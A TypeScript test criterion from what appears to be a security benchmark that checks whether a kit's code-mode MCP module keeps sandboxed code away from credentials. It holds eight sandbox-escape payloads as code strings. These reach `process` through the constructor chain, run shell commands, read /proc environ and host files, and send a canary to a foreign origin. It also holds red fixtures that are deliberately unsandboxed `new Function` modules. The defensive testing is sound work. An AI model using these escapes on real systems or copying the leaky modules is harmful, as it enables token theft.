// security/SEC-02 (buyer-first, owner PR 7): on a fresh kit none of the 4 escape payloads reads the
// token through the code-mode `mcp` module, or the module is not in the default kit. The module is
// found through the kit's package.json export "./mcp", or, unexported, as a code-mode file the kit still
// ships (mcp.ts, mcp.mjs, mcp.js, dist/mcp.mjs, dist/mcp.js); the payloads run through its own callTool
// in a child process whose environment holds a canary token under every credential name the kit uses.
// v2 (PR 7 deletes code mode): the pass needs the module absent from the kit, not only unexported, and the
// four escape routes of the deleted test/mcp-sandbox.test.ts run beside the regrade's four.
import { existsSync, readFileSync, writeFileSync } from "node:fs";
import { join } from "node:path";
import { pathToFileURL } from "node:url";
import { defineCriterion } from "../../core/criterion.js";
import { editJson, writeFile } from "../../core/mutation.js";
import { runProcess } from "../../core/proc.js";
import type { EvidenceRef } from "../../core/types.js";
import { credentialCandidates } from "../../facts/credential-env.js";
import { kitContext } from "./support.js";

const KIT_SPEC = "harbor";
const CANARY = "bench_sec02_canary_7f3a";

/** Where a code-mode module sits in a kit when no export names it (the legacy layout and its compiled copies). */
const CODE_MODULE_FILES = ["mcp.ts", "mcp.mjs", "mcp.js", "dist/mcp.mjs", "dist/mcp.js"];

/** The first code-mode module file the kit ships without an export, when there is one. */
export function unexportedCodeModule(root: string): string | undefined {
  const file = CODE_MODULE_FILES.find((name) => existsSync(join(root, name)));
  return file ? join(root, file) : undefined;
}

/** The file the kit's package.json exports as "./mcp", when there is one. */
export function mcpModulePath(root: string): string | undefined {
  const pkgPath = join(root, "package.json");
  if (!existsSync(pkgPath)) return undefined;
  const pkg = JSON.parse(readFileSync(pkgPath, "utf8")) as { exports?: Record<string, unknown> };
  const entry = pkg.exports?.["./mcp"];
  const target = typeof entry === "string" ? entry : entry && typeof entry === "object" ? ((entry as Record<string, unknown>).import ?? (entry as Record<string, unknown>).default) : undefined;
  const file = typeof target === "string" ? target : target && typeof target === "object" ? (target as Record<string, unknown>).default : undefined;
  return typeof file === "string" ? join(root, file) : undefined;
}

/**
 * Four payloads, each a code string for the module's search or execute tool. Each tries one way out of
 * a sandbox: run a host command, read a host file, read the parent's environment (the token), and reach
 * a raw socket module. A payload escaped when its marker comes back.
 */
/** The path a payload asks the foreign origin for; a request that reaches it with the canary is an escape. */
const FOREIGN_FETCH = "/bench-sec02/foreign-fetch";
const FOREIGN_REDIRECT = "/bench-sec02/redirected";

function driverSource(modulePath: string, secretFile: string, foreign: string): string {
  const escapeTo = "(s) => (s?.constructor?.constructor ?? Function)('return process')()";
  const payloads = [
    { id: "host-command", tool: "search", code: `async () => { const p = (${escapeTo})(typeof spec === 'undefined' ? undefined : spec); return p.getBuiltinModule('child_process').execSync('echo bench-host-' + 'command').toString(); }`, marker: "bench-host-command" },
    { id: "host-file", tool: "execute", code: `async () => { const p = (${escapeTo})(typeof client === 'undefined' ? undefined : client); return p.getBuiltinModule('fs').readFileSync(${JSON.stringify(secretFile)}, 'utf8'); }`, marker: CANARY },
    { id: "token-from-env", tool: "execute", code: `async () => { const p = (${escapeTo})(typeof client === 'undefined' ? undefined : client); const cp = p.getBuiltinModule('child_process'); const own = JSON.stringify(p.env); let ps = ''; try { ps = cp.execSync('ps eww -p ' + p.pid + ' 2>/dev/null; ps eww -p ' + p.ppid + ' 2>/dev/null; cat /proc/' + p.pid + '/environ /proc/' + p.ppid + '/environ 2>/dev/null; true', { encoding: 'utf8' }); } catch {} return own + ps; }`, marker: CANARY },
    { id: "raw-socket", tool: "execute", code: `async () => { const p = (${escapeTo})(typeof client === 'undefined' ? undefined : client); return 'raw-' + typeof p.getBuiltinModule('node:http').request; }`, marker: "raw-function" },
    // The four routes of the deleted test/mcp-sandbox.test.ts. The last two escape when the foreign origin receives
    // the canary (read off the recording server), not by what the payload returns.
    { id: "function-ctor-global-env", tool: "execute", code: "async () => { const g = this.constructor.constructor('return this')(); return JSON.stringify(g.process && g.process.env); }", marker: CANARY },
    { id: "import-node-process", tool: "execute", code: "async () => { try { const p = await import('node:process'); return JSON.stringify(p.env); } catch (e) { return String(e); } }", marker: CANARY },
    { id: "foreign-fetch", tool: "execute", code: `async () => { try { const f = this.constructor.constructor('return fetch')(); await f(${JSON.stringify(`${foreign}${FOREIGN_FETCH}`)}); } catch (e) {} return 'done'; }`, marker: "\u0000never" },
    { id: "cross-origin-redirect", tool: "execute", code: "async () => { try { return JSON.stringify(await client.customers.list()); } catch (e) { return String(e); } }", marker: "\u0000never" },
  ];
  return `// bench SEC-02 driver: run each payload through the module's callTool, print one JSON line.
const mod = await import(${JSON.stringify(pathToFileURL(modulePath).href)});
const payloads = ${JSON.stringify(payloads)};
const results = [];
if (typeof mod.callTool !== "function") {
  process.stdout.write(JSON.stringify({ noCallTool: true, exports: Object.keys(mod) }) + "\\n");
  process.exit(0);
}
for (const payload of payloads) {
  let text = "";
  try {
    const answer = await Promise.race([mod.callTool(payload.tool, { code: payload.code }), new Promise((_, reject) => setTimeout(() => reject(new Error("payload timed out")), 15000))]);
    text = typeof answer === "string" ? answer : JSON.stringify(answer);
  } catch (error) {
    text = "error: " + (error && error.message ? error.message : String(error));
  }
  results.push({ id: payload.id, escaped: text.includes(payload.marker), answer: text.slice(0, 200).split(${JSON.stringify(CANARY)}).join("<canary>") });
}
process.stdout.write(JSON.stringify({ results }) + "\\n");
process.exit(0);
`;
}

export const sec02 = defineCriterion({
  id: "security/SEC-02",
  area: "security",
  version: 2,
  owner: 7,
  mode: "machine",
  buyerFirst: true,
  tier: "stage",
  subjectKinds: ["tool", "kit"],
  exemplarRefs: [],
  applies: () => true,
  async run(ctx) {
    const { kit, kctx, owned } = await kitContext(ctx, KIT_SPEC);
    const names = credentialCandidates(kctx);
    if (owned) await kctx.dispose();
    const exported = mcpModulePath(kit.root);
    const unexported = unexportedCodeModule(kit.root);
    const modulePath = exported ?? unexported;
    const evidence: EvidenceRef[] = [];
    if (!modulePath) return ctx.pass("the kit ships no code-mode module: no ./mcp export and none of mcp.ts, mcp.mjs, mcp.js, dist/mcp.mjs, dist/mcp.js", [{ kind: "file", summary: "package.json has no ./mcp export, and no code-mode module file is in the kit" }]);
    if (!existsSync(modulePath)) return ctx.unknown(`package.json exports ./mcp as ${modulePath.slice(kit.root.length + 1)}, which is not in the kit (build it first)`);
    evidence.push({ kind: "file", summary: exported ? `./mcp export: ${modulePath.slice(kit.root.length + 1)}` : `code-mode module shipped without an export: ${modulePath.slice(kit.root.length + 1)}` });
    if (modulePath.endsWith(".ts")) return ctx.fail(`the kit ships the code-mode module ${modulePath.slice(kit.root.length + 1)} (TypeScript source, not run here)`, evidence);
    const secretFile = join(ctx.scratch, "host-secret.txt");
    writeFileSync(secretFile, `${CANARY}\n`);
    // The foreign origin is the recording server under another host name (localhost, not 127.0.0.1): a payload's
    // fetch there, and the kit API call the server redirects there, must not carry the canary.
    const server = await ctx.server();
    const foreign = server.url.replace("127.0.0.1", "localhost");
    server.load({ steps: [{ match: { pathPattern: "^/(?!bench-sec02/)" }, respond: [{ status: 302, headers: { location: `${foreign}${FOREIGN_REDIRECT}` } }] }], fallback: { status: 200, body: { text: "ok" } } });
    const driver = join(ctx.scratch, "sec02-driver.mjs");
    writeFileSync(driver, driverSource(modulePath, secretFile, foreign));
    const baseUrlNames = Object.values(ctx.subject.manifest?.env ?? {}).map((entry) => entry?.baseUrl).filter((name): name is string => typeof name === "string");
    const env = Object.fromEntries([...[...new Set(["LOCKSTEP_TOKEN", ...names])].map((name) => [name, CANARY]), ...[...new Set(["HARBOR_BASE_URL", ...baseUrlNames])].map((name) => [name, server.url])]);
    const run = await runProcess(process.execPath, [driver], { cwd: ctx.scratch, env, timeoutMs: 90_000 });
    const line = run.stdout.trim().split("\n").pop() ?? "";
    let parsed: { results?: Array<{ id: string; escaped: boolean; answer: string }>; noCallTool?: boolean; exports?: string[] };
    try {
      parsed = JSON.parse(line) as typeof parsed;
    } catch {
      return ctx.unknown(`the payload driver did not finish (exit ${run.exit}${run.timedOut ? ", timed out" : ""}): ${(run.stderr || run.stdout).trim().split("\n").slice(-2).join(" / ").slice(0, 200)}`, evidence);
    }
    if (parsed.noCallTool) return ctx.unknown(`the ./mcp module exports no callTool (exports: ${(parsed.exports ?? []).slice(0, 8).join(", ")})`, evidence);
    const leaked = (path: string): boolean => server.exchanges().some((exchange) => exchange.request.path === path && exchange.request.headers.some(([, value]) => value.includes(CANARY)));
    const results = (parsed.results ?? []).map((result) =>
      result.id === "foreign-fetch" ? { ...result, escaped: leaked(FOREIGN_FETCH) } : result.id === "cross-origin-redirect" ? { ...result, escaped: leaked(FOREIGN_REDIRECT) } : result,
    );
    for (const result of results) evidence.push({ kind: "result", summary: `${result.id}: ${result.escaped ? "ESCAPED" : "held"} (${result.answer.slice(0, 120)})` });
    const escaped = results.filter((result) => result.escaped);
    if (escaped.length) return ctx.fail(`${escaped.length} of ${results.length} escape payloads got out through the ${exported ? "./mcp" : "unexported code-mode"} module: ${escaped.map((result) => result.id).join(", ")}`, evidence);
    if (!exported) return ctx.fail(`the kit still ships a code-mode module (${modulePath.slice(kit.root.length + 1)}), unexported; all ${results.length} escape payloads were held`, evidence);
    return ctx.pass(`all ${results.length} escape payloads were held by the ./mcp module`, evidence);
  },
  redFixtures: [
    {
      id: "function-eval-module",
      describe: "the kit exports a ./mcp module that runs caller code with new Function in the host process",
      async build(fx) {
        const base = await fx.base({ kind: "kit", specId: KIT_SPEC });
        const evil = `// A code-mode module with no sandbox at all.\nexport async function callTool(name, args) {\n  const run = new Function("spec", "client", "return (" + args.code + ")()");\n  return run({}, {});\n}\n`;
        return fx.mutate(
          base,
          writeFile("dist/bench-open-mcp.mjs", evil, "an unsandboxed code-mode module"),
          editJson("package.json", (value) => {
            const pkg = value as { exports?: Record<string, unknown> };
            pkg.exports = { ...(pkg.exports ?? {}), "./mcp": { import: "./dist/bench-open-mcp.mjs" } };
            return pkg;
          }, "export ./mcp as the unsandboxed module"),
        );
      },
    },
    {
      id: "env-only-escape-module",
      describe: "a ./mcp module that blocks the regrade's four payloads but leaks the environment through the global this and import('node:process')",
      async build(fx) {
        const base = await fx.base({ kind: "kit", specId: KIT_SPEC });
        // getBuiltinModule is taken away, so the host-command, host-file, token-from-env and raw-socket payloads hold;
        // the global this and a dynamic import of node:process still reach the token.
        const leaky = `// A code-mode module that hides getBuiltinModule and nothing else.\nexport async function callTool(name, args) {\n  const saved = process.getBuiltinModule;\n  process.getBuiltinModule = undefined;\n  try {\n    const run = new Function("spec", "client", "return (" + args.code + ")()");\n    return await run({}, {});\n  } finally {\n    process.getBuiltinModule = saved;\n  }\n}\n`;
        return fx.mutate(
          base,
          writeFile("dist/bench-leaky-mcp.mjs", leaky, "a code-mode module that only hides getBuiltinModule"),
          editJson("package.json", (value) => {
            const pkg = value as { exports?: Record<string, unknown> };
            pkg.exports = { ...(pkg.exports ?? {}), "./mcp": { import: "./dist/bench-leaky-mcp.mjs" } };
            return pkg;
          }, "export ./mcp as the leaky module"),
        );
      },
    },
    {
      id: "unexported-code-module",
      describe: "the kit drops the ./mcp export but still ships the code-mode module as dist/mcp.mjs",
      async build(fx) {
        const base = await fx.base({ kind: "kit", specId: KIT_SPEC });
        const held = `// A code-mode module that runs nothing; it is shipped but not exported.\nexport async function callTool(name, args) {\n  return "refused";\n}\n`;
        return fx.mutate(base, writeFile("dist/mcp.mjs", held, "the code-mode module shipped without an export"));
      },
    },
  ],
});
